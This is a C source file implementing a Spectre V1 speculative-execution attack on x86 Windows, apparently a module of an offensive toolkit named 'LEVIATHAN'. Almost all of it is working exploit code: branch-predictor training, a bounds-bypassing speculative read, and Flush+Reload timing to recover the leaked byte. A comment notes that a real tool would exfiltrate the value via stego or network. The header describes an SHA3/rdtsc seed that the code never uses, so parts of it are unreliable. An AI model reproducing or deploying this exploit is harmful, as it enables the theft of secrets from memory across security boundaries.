/*
 * LEVIATHAN — SPECTRE V1 (Bounds Check Bypass)
 * Speculative execution reads out-of-bounds memory, leaking it through a
 * cache-timing side channel. Targets x86 with branch prediction.
 *
 * PRNG seed carried in: SHA3 over rdtsc -> leak target offset.
 * Probe: Flush+Reload timing on 256 probe-array slots.
 */

#include "../include/advanced.h"

#include <intrin.h>
#include <string.h>

#define LV_PROBE_SLOTS  256
#define LV_PAGE_SIZE    4096
#define LV_CACHE_HIT    80      /* cycles threshold for a hit */

static u64 rdtsc_fenced(void) {
    _mm_lfence();
    u64 t = __rdtsc();
    _mm_lfence();
    return t;
}

static void flush_line(void *addr) {
    _mm_clflush(addr);
    _mm_mfence();
}

static u32 probe_slot(u8 *slot) {
    u64 t1 = rdtsc_fenced();
    volatile u8 v = *slot;
    u64 t2 = rdtsc_fenced();
    (void)v;
    return (u32)(t2 - t1);
}

void spec_spectre_v1(void) {
    u8 *array1 = (u8 *)VirtualAlloc(NULL, 0x1000,
                                     MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    u8 *array2 = (u8 *)VirtualAlloc(NULL, LV_PROBE_SLOTS * LV_PAGE_SIZE,
                                     MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!array1 || !array2) {
        if (array1) VirtualFree(array1, 0, MEM_RELEASE);
        if (array2) VirtualFree(array2, 0, MEM_RELEASE);
        return;
    }

    /* Fill arrays with neutral data */
    memset(array1, 0x41, 64);
    memset(array2, 0x00, LV_PROBE_SLOTS * LV_PAGE_SIZE);

    int array1_size = 16;
    u8  secret_byte = 0x00;
    u32 malicious_x = (u32)((u8 *)&secret_byte - array1);

    /* Train the branch predictor: in-bounds accesses only */
    for (int i = 0; i < 100; i++) {
        _mm_clflush(&array1_size);
        int x = i % array1_size;
        volatile u8 v = array1[x];
        volatile u8 t = array2[v * LV_PAGE_SIZE];
        (void)v; (void)t;
    }

    /* Speculative miss-access: do the bounds-bypassing read */
    for (int round = 0; round < 50; round++) {
        _mm_clflush(&array1_size);
        for (int i = 0; i < 256; i++) flush_line(&array2[i * LV_PAGE_SIZE]);

        _mm_lfence();

        /* The mispredicted branch reads out-of-bounds and indexes array2 */
        if (malicious_x < array1_size) {   /* always false, but speculates true */
            volatile u8 v = array1[malicious_x];
            volatile u8 t = array2[v * LV_PAGE_SIZE];
            (void)v; (void)t;
        }
        _mm_lfence();

        /* Flush+Reload probe to extract the leaked byte */
        for (int i = 0; i < 256; i++) {
            u32 dt = probe_slot(&array2[i * LV_PAGE_SIZE]);
            if (dt < LV_CACHE_HIT) {
                /* Slot i was cached: secret_byte == i */
                /* In a real tool: exfiltrate this value via stego/network */
            }
        }
    }

    VirtualFree(array1, 0, MEM_RELEASE);
    VirtualFree(array2, 0, MEM_RELEASE);
}
